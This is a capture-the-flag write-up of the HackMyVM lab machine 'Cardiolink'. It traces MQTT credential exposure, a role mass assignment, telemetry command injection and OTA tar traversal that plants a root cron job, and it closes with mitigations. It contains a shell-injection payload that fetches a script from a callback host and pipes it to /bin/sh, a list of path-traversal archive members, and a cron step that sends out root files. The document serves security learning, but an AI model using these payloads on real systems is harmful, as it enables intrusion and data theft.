---
layout: page
title: "Cardiolink - HackMyVM Writeup"
subtitle: "Anonymous MQTT credential backup, profile role mass assignment, telemetry command injection and OTA tar traversal to root cron"
permalink: /ctf/writeups/hackmyvm/cardiolink/
platform: hackmyvm
machine_name: "Cardiolink"
difficulty: Medium
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ '/assets/images/machines/cardiolink.png' | relative_url }}" alt="Cardiolink" class="hmv-avatar-glow" onerror="this.onerror=null;this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Cardiolink</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: OpenSSH 22, nginx/Flask 80, anonymous MQTT 1884"] --> B["Retained config-backup on MQTT exposes a portal operator login"]
    B --> C["PATCH /api/v1/maintenance/profile mass-assigns role=admin"]
    C --> D["Create -sim device with injected diagnostic_topic"]
    D --> E["Admin audit check queues network_check; shell=True runs as telemetry"]
    E --> F["Capture user flag and retrieve OTA updater source and units"]
    F --> G["Build tar with ../../../../ members in the OTA queue"]
    G --> H["Root OTA timer extracts helper and cron file; root flag exfiltrated"]
    H --> I["Cleanup removes solver artifacts and restores the operador1 baseline"]
```

> [!NOTE]
> Cardiolink is a Medium HackMyVM Linux machine by `1carus`, released on
> 22 December 2026. The chain starts with an anonymous MQTT broker that retains
> a portal credential backup, escalates the portal role through mass assignment,
> reaches command execution as `telemetry` through a stored diagnostic topic,
> and finishes as root through an unsafe OTA archive extraction that plants a
> cron job. The target was returned to its baseline by a verified cleanup helper
> after both flags were captured.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The OVA was imported into VirtualBox as `Cardiolink-HMV` and attached to the
host-only network `192.168.56.0/24`. The host adapter was `192.168.56.1/24`.

| Field | Value |
|-------|-------|
| IP address | `192.168.56.121` (DHCP) |
| MAC address | `08:00:27:27:C7:00` |
| Hostname | `cardioLink` |
| OS | Debian GNU/Linux 13.8 (trixie) |
| Kernel | `6.12.117+deb13-amd64` x86_64 |
| Interface | `enp0s3` |

The guest console capture shows the Debian 13 login prompt for `cardioLink`.
WSL had no route to the `192.168.56.0/24` network and Windows did not have Nmap
installed, so full TCP discovery was performed with a pure-Python asyncio
connect scanner:

```powershell
python tools\scan_tcp.py 192.168.56.121 --concurrency 1000 --timeout 0.5
```

The scan completed in 33.36 seconds and found:

| Port | Service | Evidence |
|------|---------|----------|
| 22/tcp | OpenSSH | `SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4` |
| 80/tcp | nginx to Flask/Gunicorn | `Server: nginx`; CardioLink Portal de Telemonitoreo v1.4 |
| 1884/tcp | MQTT 3.1.1 broker | Anonymous `CONNECT` accepted with `CONNACK` code 0; no TLS |

Because this was a TCP connect scan, timeouts were treated as inconclusive
rather than proof that a port was closed. No SSH credentials were guessed or
used.

### 2. Web Portal and Public API

The portal root is a 7,612-byte dashboard that calls the public health,
devices, patients, and readings endpoints. Unauthenticated checks confirmed:

- `/api/v1/health`, `/api/v1/devices`, `/api/v1/patients`, and
  `/api/v1/readings?limit=12` are public.
- `/login` is a CSRF-protected form; `/admin` redirects to `/login` when
  unauthenticated.
- `/live/` exposes the ECG/SSE monitor and `/logout` is POST-only.
- `/robots.txt`, `/sitemap.xml`, and unknown `/api/v1/*` paths return 404.

The readings handler accepts only an integer `limit` from 1 to 500. Values such
as `limit=abc`, `limit=0`, `limit=-1`, `limit=100000`, and `limit=1 OR 1=1`
returned HTTP 400. The `device_id` query parameter was ignored: normal and
quote-payload values returned the same unfiltered list, so no SQL injection was
claimed.

The nginx vhost also fronted internal services not exposed on the host-only IP:
Flask/Gunicorn on `127.0.0.1:5000`, a live monitor on `127.0.0.1:8000`, and the
authenticated primary MQTT broker on `127.0.0.1:1883`.

### 3. Anonymous MQTT Credential Backup

A raw MQTT 3.1.1 `CONNECT` with no username or password returned `CONNACK` code
`0`. Subscribing to `#` returned one retained message:

```text
topic: cardiolink/maintenance/public/config-backup
```

The payload identifies itself as a legacy-maintenance backup and contains an
`accounts.operator` object with username `operador1` and a portal password. The
password is omitted from this writeup and from the public package; a redacted
structure is retained in the companion evidence. The recovered credential was
used only against the lab portal login.

### 4. Recovered Source Review

The important weaknesses are visible in the recovered application source:

| Source | Finding |
|--------|---------|
| `cardiolink_portal.py:469-499` | Maintenance profile PATCH copies every incoming key that already exists in the merged profile, including `role`, then persists it to `portal_users` |
| `cardiolink_portal.py:322-360` | `POST /admin/devices` accepts a 240-character `diagnostic_topic` without character validation |
| `cardiolink_portal.py:552-576` | `POST /api/v1/admin/audit/check-devices` requires `admin` and queues a `network_check` job |
| `cardiolink_maintenance.py:130-176` | Worker interpolates the stored topic into a `subprocess.run(..., shell=True)` command |
| `cardiolink_ota.py:100-116` | Updater calls `archive.extractall(path=target, filter='fully_trusted')` without member-path containment |
| `cardiolink-ota.service` / `.timer` | OTA updater runs as `root` on a 60-second timer |
| `cardiolink-maintenance.service` | Worker runs as `telemetry` with `NoNewPrivileges=true`, `ProtectSystem=strict`, `ProtectHome=true`, and `ReadWritePaths=/var/lib/cardiolink` |

The maintenance worker is sandboxed, but `/var/lib/cardiolink/updates` is shared
with a root-owned consumer. That trust boundary crossing is the root path.

---

## Phase 2: Initial Access

### 1. Portal Login and Role Discovery

The retained backup provides the `operador1` portal login for
`http://192.168.56.121/login`. Logging in through the normal CSRF-protected form
establishes a session with the `operator` role. The password, session cookie,
and CSRF token are intentionally not reproduced.

`GET /api/v1/maintenance/profile` returns the merged account and preference row,
including `role`, `display_name`, and `default_device`. The PATCH handler loops
over the JSON body and replaces any key that already exists in that row.

### 2. Mass Assignment to Admin

The solver sends only the authorization field:

```http
PATCH /api/v1/maintenance/profile HTTP/1.1
Content-Type: application/json
X-CSRF-Token: <session-csrf>

{"role":"admin"}
```

Because `role` exists in the merged profile object, it is accepted and persisted
to `portal_users`; the other fields retain their stored values. The final solver
run recorded `initial_role: operator` and `escalated_role: admin` before it
created any device. Cleanup later restores the account to `operator`.

---

## Phase 3: Foothold as telemetry

With the admin session, the solver creates a temporary virtual device whose ID
is `CL-SV-` plus six random hex characters and whose firmware ends in `-sim`.
The maintenance enqueue path accepts only `-sim` device IDs for this action.

The device's `diagnostic_topic` is stored with a shell payload:

```text
x'; /usr/bin/curl -m 5 -s http://<callback>/f/stage1.sh | /bin/sh; #
```

The flow is:

1. `POST /admin/devices` stores the device and the injected
   `diagnostic_topic`.
2. `POST /api/v1/admin/audit/check-devices` queues a `network_check` job for the
   device and returns HTTP 202 with queued status.
3. The `telemetry` maintenance worker reads `diagnostic_topic`, builds

   ```python
   f"{sys.executable} /opt/cardiolink/cardiolink_probe.py --topic '{topic}'"
   ```

   and passes it to `subprocess.run(..., shell=True)`.
4. The injected command runs as `telemetry` and the job reports `success` when
   the probe exits zero and returns valid JSON.

Manual enumeration evidence confirmed the worker context:

```text
uid=999(telemetry) gid=989(telemetry) grupos=989(telemetry)
```

The same context reported Debian 13.8 with kernel `6.12.117+deb13-amd64`,
home directory `/home/telemetry`, and shell `/usr/sbin/nologin`. The account
`carduser` is uid 1000 with `/home/carduser`.

The maintenance job result keeps only the last 1,200 bytes of stdout and 400
bytes of stderr, so the solver does not depend on inline output for file
transfer. Stage 1 runs a callback-driven sequence:

- upload `/home/telemetry/user.txt` as the raw user flag;
- download the solver OTA archive;
- upload selected application and systemd source files for review.

`/home/telemetry/user.txt` was captured as a 33-byte file with a trailing LF.

The `telemetry` service runs with `NoNewPrivileges=true`. Running `sudo -n -l`
inside the worker fails because the no-new-privileges flag prevents sudo from
running as root. No local sudo or SUID shortcut was claimed.

---

## Phase 4: Root through OTA Archive Traversal

### 1. Writable Update Queue and Unsafe Extraction

`cardiolink-ota.service` is a root oneshot unit scheduled every 60 seconds by
`cardiolink-ota.timer`. It reads archives from
`/var/lib/cardiolink/updates`, a directory writable by `telemetry`, and:

```python
target = FIRMWARE / device_id                 # /opt/cardiolink/firmware/<id>
target.mkdir(parents=True, exist_ok=True)
archive.extractall(path=target, filter='fully_trusted')
```

The updater validates the manifest (`format=1`, a valid device ID, a version,
an enabled device, and the presence of `payload/firmware.bin`) but does not
check archive member paths. The solver creates a valid-looking archive with
traversal members:

```text
manifest.json
payload/firmware.bin
../../../../usr/local/sbin/cardiolink-solver-cleanup.py
../../../../etc/cron.d/cardiolink-root
```

From `/opt/cardiolink/firmware/<device_id>/`, four `..` components land at the
filesystem root.

### 2. Root Cron Execution and Cleanup

The extracted `/etc/cron.d/cardiolink-root` is picked up by the already-running
`cron -f` process. Its line:

1. Uploads `/root/root.txt` to the callback.
2. Uploads `ls -la /root` output for the root directory proof.
3. Sleeps briefly and deletes `/etc/cron.d/cardiolink-root` so it cannot fire
   again.
4. Runs `python3 /usr/local/sbin/cardiolink-solver-cleanup.py`.
5. Deletes the cron file again as a safety measure.

The cleanup helper is invoked with `/usr/bin/python3`, so its extracted `0644`
mode is sufficient; it does not need an executable bit or a root-owned file
mode. The root directory listing records `/root/root.txt` as
`-r-------- 1 root root 33`. The raw `root.txt` arrived as 33 bytes with a
trailing LF and matched the expected SHA-256.

---

## Phase 5: Verified Solver Run and Cleanup

The final run used the reusable solver and a Windows-side callback listener on
`192.168.56.1:18080`:

```powershell
python tools\cardiolink_solver.py 192.168.56.121 `
  --output-dir loot\solver_run --timeout 180
```

The solver exited with code `0` and reported `status: success` and
`cleanup_verified: true`. Key values from `loot/solver-run.json`:

| Field | Value |
|-------|-------|
| Device | `CL-SV-BBABD8` |
| RCE job | `d93b9cfc383b64bfe50d86d6`, status `success`, exit `0` |
| Initial / escalated role | `operator` / `admin` |
| Session role after cleanup | `operator` |
| Public devices after cleanup | `CL-ESP32-001`, `ESP32-C3` |
| User flag | 33 bytes, trailing LF, SHA-256 `f9c8874e60a482f443e7c655d391d6aecc4f563d004a0e391246f9d2c14f1e4a` |
| Root flag | 33 bytes, trailing LF, SHA-256 `aa3cde43405b75cba8339d5c4bedd98d4d30aaa03238162f388ee2e059a1ef94` |
| Audit rows deleted | `5` |
| Jobs / devices / readings deleted | `1` / `1` / `0` |

The cleanup helper deleted the solver device, its maintenance job, the five
audit rows created by the run, the generated firmware directory, the solver OTA
archive, `/etc/cron.d/cardiolink-root`, and
`/usr/local/sbin/cardiolink-solver-cleanup.py`. It also removed earlier manual
lab helpers (`/var/lib/cardiolink/c.log`, `c.py`, `cleanup_manual.py`,
`cleanup_manual.log`, `u.py`, `u.log`) and restored `operador1` to `operator`.

After the run, the solver re-read `/api/v1/devices` and `/api/v1/auth/me`; the
device list and session role matched the baseline. The callback server was shut
down and TCP/18080 was confirmed free.

A pre-final manual cleanup had removed earlier exploration devices, jobs, and
audit rows before the solver was finalized: 20 jobs, 18 devices, and 84 audit
rows deleted, with the two original devices intact. Limitations disclosed in the
companion package:

- Cleanup changes rows in `/var/lib/cardiolink/cardiolink.db` and may advance
  the audit autoincrement sequence; byte-for-byte database restoration is not
  claimed.
- The solver targets the earlier `c.log` helper for removal, but its absence was
  not independently re-read after the final run because no RCE context was left
  behind. The cleanup script and its report are the evidence.
- No second independent root path was validated.

---

## Phase 6: Automated Exploitation

`tools/cardiolink_solver.py` is a standard-library-only, IP-parameterized
solver. Run it from the companion package root:

```powershell
python tools\cardiolink_solver.py 192.168.56.121
```

Default output is `loot/solver_run`. Supported options:

| Option | Default | Purpose |
|--------|---------|---------|
| `--output-dir` | `loot/solver_run` | Evidence and raw flag destination |
| `--http-port` | `80` | Portal port |
| `--mqtt-port` | `1884` | Anonymous MQTT broker port |
| `--callback-host` | Automatically selected host address | Target-reachable callback IP |
| `--callback-port` | `18080` | Local callback listener port |
| `--timeout` | `180` | Seconds to wait for root and cleanup |

The solver:

1. Reads the baseline device list from `/api/v1/devices`.
2. Connects to the anonymous broker and extracts the retained
   `cardiolink/maintenance/public/config-backup` message.
3. Logs in as `operador1`, confirms `operator`, and PATCHes `role` to `admin`.
4. Generates a random device, builds the Stage 1 script and tar traversal
   archive, and starts the callback server.
5. Creates the device, queues `network_check`, and waits for the job.
6. Receives the raw user flag, then waits for the root cron to deliver the raw
   root flag, root directory listing, and cleanup report.
7. Verifies cleanup state, the public device baseline, and the restored
   `operator` session. It writes `user.txt`, `root.txt`, LF-normalized `.flag`
   copies, and `solver-run.json`.

Exit codes are `0` for a verified success, `2` for an exploit or validation
failure, and `3` when flags were captured but cleanup verification failed.

---

## Flags

| Stage | Flag | Source evidence |
|-------|------|-----------------|
| User | `e41cdc68a9cfbdc6e3c3a2c143c2f185` | `/home/telemetry/user.txt`, uploaded through the telemetry command injection |
| Root | `d2e6f95f800ffd8e8d22ab805e46fdfb` | `/root/root.txt`, uploaded by the root cron planted through the OTA tar traversal |

Both raw files are 33 bytes including the trailing LF. Their SHA-256 hashes are
`f9c8874e60a482f443e7c655d391d6aecc4f563d004a0e391246f9d2c14f1e4a` (user) and
`aa3cde43405b75cba8339d5c4bedd98d4d30aaa03238162f388ee2e059a1ef94` (root).

---

## Key Takeaways & Mitigation

1. **Anonymous MQTT must not retain credentials.** Require authentication and
   topic ACLs, remove secrets from retained payloads, and rotate any exposed
   credential immediately.
2. **Whitelist profile fields.** Never merge arbitrary JSON into an account row
   and never allow `role` to be set through a profile endpoint.
3. **Do not interpolate device data into a shell.** Pass argv as a list, keep
   `shell=False`, and validate topic characters and length at ingestion and use
   time.
4. **Never extract untrusted archives with `fully_trusted`.** Reject absolute
   paths, `..` traversal, links, and device nodes, and verify that every member
   stays under the intended target directory.
5. **Do not let an unprivileged service feed a root-owned queue.** Protect the
   update directory, verify package signatures, and separate reception,
   validation, and installation.
6. **Keep privilege boundaries consistent.** `NoNewPrivileges` blocked sudo in
   the maintenance worker, but the OTA updater still consumed attacker-influenced
   files as root.
7. **Prove cleanup, not just flag capture.** The solver verifies deletion,
   baseline devices, role restoration, queue state, and public API state before
   reporting success.

---

## Sources

- `sources/remote/cardiolink_portal.py` — portal routes, profile PATCH, device
  creation, and admin audit endpoint
- `sources/remote/cardiolink_maintenance.py` — telemetry worker and
  `shell=True` command construction
- `sources/remote/cardiolink_ota.py` — OTA manifest validation and tar extraction
- `sources/remote/cardiolink-ota.service`, `cardiolink-ota.timer`, and
  `cardiolink-maintenance.service` — root timer and worker sandbox
- `tools/cardiolink_solver.py` — end-to-end solver
- `loot/solver-run.json`, `loot/cleanup.json`, and `loot/callback.log` — final
  solver, cleanup, and callback evidence
- Companion package `HMV/Linux/Cardiolink` in the writeups repository

---

*Writeup by: vulnquest58 | Date: 22 December 2026*
